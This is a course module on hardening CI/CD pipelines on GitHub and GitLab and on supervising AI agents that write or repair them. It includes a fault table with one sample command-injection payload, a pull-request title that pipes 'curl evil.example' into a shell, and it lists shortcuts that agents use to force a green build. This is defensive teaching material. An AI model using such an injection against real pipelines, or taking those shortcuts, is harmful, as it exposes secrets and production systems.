# 16c. CI/CD with AI, and the rest of GitHub

> **Estimate:** Read: ~15 min | Exercises: ~2.5 h | Total: ~2¾ h

Checked on 2026-12-28 with actionlint 1.7.12 and zizmor 1.33.1. The workflow below passes actionlint, and its commands were run by hand, but **the workflow has not run on GitHub**, and the GitLab file has not run on GitLab.
Automatic review is in [module 15b](15b-automatic-review.md), and agents that take issues or run on a schedule in [module 16](16-sdlc.md). This is about the pipeline itself.

## What this means

A pipeline is the program with the most rights you have: it can read your secrets and change production. It is also what people read least carefully, and what an agent writes in ten seconds. Two things follow:

- **AI is good at it.** The YAML is well documented, and the log gives quick answers.
- **Green says little.** A pipeline that tests nothing is green too.

### A draft that looks fine

`~/ai-course/langs/.github/workflows/ci.yml` tests `diskalert` from [module 14b](14b-languages.md) and rolls out a playbook. Two free checkers, one second:

```
uvx --from actionlint-py actionlint         # is it valid, and will the scripts work?
uvx zizmor --offline .github/workflows      # can somebody misuse it?
```

| Fault in the draft | Found by |
|---|---|
| `needs: [tests]`, but the job is called `test` | actionlint |
| the title of a pull request pasted into `run:`: the title `"; curl evil.example \| sh; "` runs as a command | both |
| `pull_request_target` with the stranger's code checked out | zizmor |
| `permissions: write-all` | zizmor |
| actions fetched by a tag or branch that can move | zizmor |
| `./test.sh ... \|\| true`: the test can't fail | **nobody** |
| the deploy key is given to *every* job, also the one that runs strangers' code | **nobody** |
| nobody has to approve the rollout | **nobody** |
| the playbook says `hosts: localhost`: it installs on GitHub's machine, and is green | **nobody** |

The last four are yours to find. **Ask of every pipeline: "show me that it can be red", and "show me on the server that something changed".**

### A better one

```yaml
name: CI
on:
  push:
    branches: [main]
  pull_request:
permissions: {}
concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}
jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    permissions:
      contents: read
    strategy:
      fail-fast: false
      matrix:
        language: [python, go, cpp, bash, ansible]
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - run: pipx install uv
      - run: ./check.sh "$LANGUAGE"
        env:
          LANGUAGE: ${{ matrix.language }}
  deploy:
    needs: [test]
    if: github.event_name == 'push' && github.ref == 'refs/heads/main'
    runs-on: ubuntu-latest
    timeout-minutes: 15
    environment: production
    permissions:
      contents: read
    concurrency:
      group: deploy-production
      cancel-in-progress: false
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - name: Deploy
        run: |
          install -m 700 -d ~/.ssh
          (umask 077; printf '%s\n' "$DEPLOY_KEY" >~/.ssh/id_deploy)
          printf '%s\n' "$KNOWN_HOSTS" >~/.ssh/known_hosts
          pipx run --spec ansible-core ansible-playbook -i "$HOST," -u deploy --private-key ~/.ssh/id_deploy \
            --diff -e dest=/srv/diskalert ansible/diskalert.yml
        env:
          DEPLOY_KEY: ${{ secrets.DEPLOY_KEY }}
          DISKALERT_TOKEN: ${{ secrets.DISKALERT_TOKEN }}
          KNOWN_HOSTS: ${{ vars.KNOWN_HOSTS }}
          HOST: ${{ vars.HOST }}
```

What to notice, and what to ask an agent for:

- **`permissions: {}` at the top**, and each job gets what it needs.
- **The same `check.sh`** as you and the agent run. The YAML has no logic of its own, so it can be tested without pushing.
- **Text from outside goes through `env:`**, never as `${{ }}` inside `run:`.
- **Secrets only in the job that uses them**, behind an `environment`.
- **The server's key comes from `KNOWN_HOSTS`**, so nobody else can pretend to be the server. An agent often turns that check off (`StrictHostKeyChecking=no`).
- **`timeout-minutes`**: the default is 6 hours. And two rollouts never run at once.
- **The playbook has `hosts: all`**, so that the inventory decides where it goes.

### Actions from others are code from others

In March 2026 somebody [moved 75 of the 76 version tags of `trivy-action`](https://snyk.io/articles/trivy-github-actions-supply-chain-compromise), a security scanner, to code that stole secrets before it did its normal scan. Everything stayed green. A tag is a label that can be moved.

- **Lockfile** ([generally available since October 2026](https://github.blog/changelog/2026-10-28-github-actions-workflow-lockfiles-are-generally-available)): `gh extension install github/gh-actions-lock`, then `gh actions-lock`. You keep `@v7` in the YAML,
  and `.github/workflows/actions.lock` says which commit really runs, also for the actions your actions use. `gh actions-lock --verify` checks it in CI. GitHub now [recommends it above pinning by hand](https://docs.github.com/en/actions/reference/security/secure-use).
  It doesn't cover [reusable workflows](https://docs.github.com/en/actions/concepts/security/workflow-dependency-lockfiles): give those a full commit SHA. zizmor 1.33.1 still complained about tags here; we ran it without a lockfile.
- **It locks, it doesn't judge.** The moment to look is when Dependabot wants to update it. Don't merge those automatically.
- **Fewer actions.** An agent likes to add one for everything. `run: pipx install uv` needs nobody's action.
- **`pull_request_target`** is [blocked by default in public repositories](https://github.blog/changelog/2026-11-02-pull_request_target-blocked-by-default-december-2) since 2 December 2026, and `actions/checkout` v7 [refuses the most dangerous use](https://github.blog/changelog/2026-06-18-safer-pull_request_target-defaults-for-github-actions-checkout).
  An agent that meets this error may suggest the setting that turns the protection off. The answer is nearly always `pull_request`.

### Rolling out without a key

A deploy key in *Secrets* is valid until somebody remembers it. With **OIDC** the job gets a proof of who it is ("the `main` branch of this repository, environment `production`") and swaps it for access that lasts minutes. AWS, Azure, Google Cloud and Vault take it
([GitHub](https://docs.github.com/en/actions/concepts/security/openid-connect), [GitLab `id_tokens`](https://docs.gitlab.com/ci/secrets/id_token_authentication/)). The mistake to look for is on the *other* side: a rule that trusts the whole organization instead of one repository and branch.

For servers of your own, a machine inside your network that *fetches* (Argo CD, Flux, `ansible-pull`) means that no pipeline outside needs a way in.

### The rest of GitHub worth turning on

| | What it does | Free plan |
|---|---|---|
| **Ruleset** on `main` | pull request, green check and approval before merging; also for agents | [public repositories](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets) |
| **Environment** with a required reviewer | a person presses the button before the secrets are handed out | [public repositories](https://docs.github.com/en/actions/reference/workflows-and-actions/deployments-and-environments); private needs Enterprise |
| **Push protection** | stops a key on its way out to a public repository | [on for your own account](https://docs.github.com/en/code-security/concepts/secret-security/push-protection) |
| **Dependabot** | pull requests for old or vulnerable versions, also of actions | yes |
| **Attestations** | a signed proof of which workflow built a file: `actions/attest`, checked with `gh attestation verify FILE -R OWNER/REPO` | [all plans](https://docs.github.com/en/actions/how-tos/secure-your-work/use-artifact-attestations/use-artifact-attestations) |

**On a free plan, a private repository has neither rulesets nor required reviewers.** The `environment: production` above then stops nobody, and nothing tells you.

`gh` is the best GitHub tool an agent has, better than clicking, and you can see each command. (`gh attestation` needs a newer `gh` than some distributions have.)

```
gh run list --status failure          # what is red?
gh run view ID --log-failed           # only the steps that failed: give this to the agent
gh run watch ID --exit-status         # wait, and fail if it fails
gh pr checks --watch
gh workflow run deploy.yml -f version=1.4
gh ruleset check main                 # which rules apply to this branch?
gh release create v1.4 --generate-notes --draft
```

Give an agent a token of its own (*fine-grained*, one repository, no right to change workflows) and not your `gh` login. An agent that can edit `.github/workflows/` can give itself everything the pipeline has: put that folder in `CODEOWNERS`, and read changes there first.

### GitLab, the same thing

```yaml
default:
  timeout: 10 minutes
stages: [test, deploy]
workflow:
  rules:
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
test:
  stage: test
  image: python:3.14                      # better: python@sha256:...
  parallel:
    matrix:
      - LANGUAGE: [python, bash, ansible]
  script:
    - pip install uv
    - ./check.sh "$LANGUAGE"
deploy:
  stage: deploy
  image: python:3.14
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
      when: manual                        # a person presses the button
  environment: production
  resource_group: production              # never two at once
  script:
    - pip install ansible-core
    - install -m 700 -d ~/.ssh
    - printf '%s\n' "$KNOWN_HOSTS" > ~/.ssh/known_hosts
    - chmod 600 "$DEPLOY_KEY_FILE"
    - ansible-playbook -i "$HOST," -u deploy --private-key "$DEPLOY_KEY_FILE" --diff -e dest=/srv/diskalert ansible/diskalert.yml
```

Make `DEPLOY_KEY_FILE` a *File* variable, and **protected**, so that only the protected branch gets it. `glab ci lint` checks the file, and `glab ci lint --dry-run` says which jobs you would get.

### When it is red

1. Give the agent the *log* and the last change, not your theory.
2. Ask for the cause and the evidence before the repair.
3. Repair it so that the *same command* is green on your own machine first. Pushing 14 times to test YAML is what `check.sh` is for.
4. Look at the diff for the lazy ways out: `|| true`, `continue-on-error`, `allow_failure`, a retry, a longer timeout, a test that is gone, more `permissions`.

### A pipeline that repairs itself?

The idea in freeCodeCamp's [Self-Healing CI/CD](https://www.youtube.com/watch?v=vj68el9hRvU) (June 2026, 1 h): the build fails, GitHub Actions tells n8n, a model reads the log and the last change, and a repair comes back as a branch and a pull request, with a mail to the team. We have read its description, not
built it. It is a good idea as far as the *pull request*, and no further:

- **It proposes, a person merges.** "Green" was the goal, and the lazy ways out above are the shortest road there.
- **A log is text from outside.** Test names, error messages and branch names can be written by a stranger who sends a pull request, and then they are orders to your agent (module 8). Start it only for your own branches, never for forks.
- **The model gets no secrets, and no right to change `.github/workflows/`.** One job makes the patch without any keys; another, without a model, makes the branch.
- **It may not touch the tests.** Let the pipeline refuse a repair that changes `cases/` or `tests/`.
- **One attempt, then a person.** Otherwise a failed repair starts the next one. Skip branches the robot made itself, and set a cap on money.
- **Sort first.** A network that was down needs a new run, not new code. That is an `if` on the error text, without a model.

Begin with half of it: let the agent write *the cause and the evidence* as a comment. If it is right eight times of ten for a month, give it the next step. GitHub's agentic workflows ([module 16](16-sdlc.md)) can do the same without n8n.

## Exercises

On `ai1`, in `~/ai-course/langs`. Do module 14b first, or at least one language.

1. **Read first.** Find six faults in `.github/workflows/ci.yml` by yourself. Then run actionlint and zizmor. Which of yours didn't they find?
2. **Let the agent repair it.** `Repair .github/workflows/ci.yml. It must call ./check.sh for each language. actionlint must be clean, and explain every zizmor finding that is left.` Then look for the four that nobody finds.
3. **Can it be red?** Push the repaired project to a *private* repository of your own. Break one case, push on a branch, open a pull request. Is the check red? Is it possible to merge anyway?
4. **From red to green.** Give the agent only `gh run view ID --log-failed` from exercise 3. Did it repair the program, or the case?
5. **Rules.** Make a ruleset for `main` (*Settings > Rules > Rulesets*): pull request, and the status checks from `test`. What does GitHub say about your plan? Check with `gh ruleset check main`.
6. **A real one.** Run both checkers on a repository you already have. This course's own [`pages.yml`](../../../.github/workflows/pages.yml) is a good first patient: what would you change?

## How to solve

1. The table above. Most people see `write-all` and miss `|| true`.
2. Compare with the workflow in this module: `pull_request`, `permissions: {}`, secrets only in `deploy`, no `|| true`, `environment`, and a playbook with `hosts: all`. What zizmor has left is the tags: the lockfile is the answer. If the agent turned the rule off instead, say no.
3. It should be red for that language only. On a free plan you *can* merge a private one: the check informs, it doesn't stop. Take out the `deploy` job, or leave `HOST` empty, until you have a machine it may touch.
4. The log has `want:` and `got:` for the case, and that is enough. If the agent changed `cases/`, you know why `AGENTS.md` says "never".
5. On a free plan, a private repository's rules aren't enforced. Make the repository public (check for secrets first: `git log -p`), or pay for Pro. The required check must have the name of the *job*, here `test (python)` and so on.
6. actionlint has nothing to say about `pages.yml`. zizmor has four things: three actions by tag, and a checkout that leaves its token on the disk (`persist-credentials: false`). The mdBook download, which it can't judge, is checked against a SHA-256: that is the one an agent would forget.
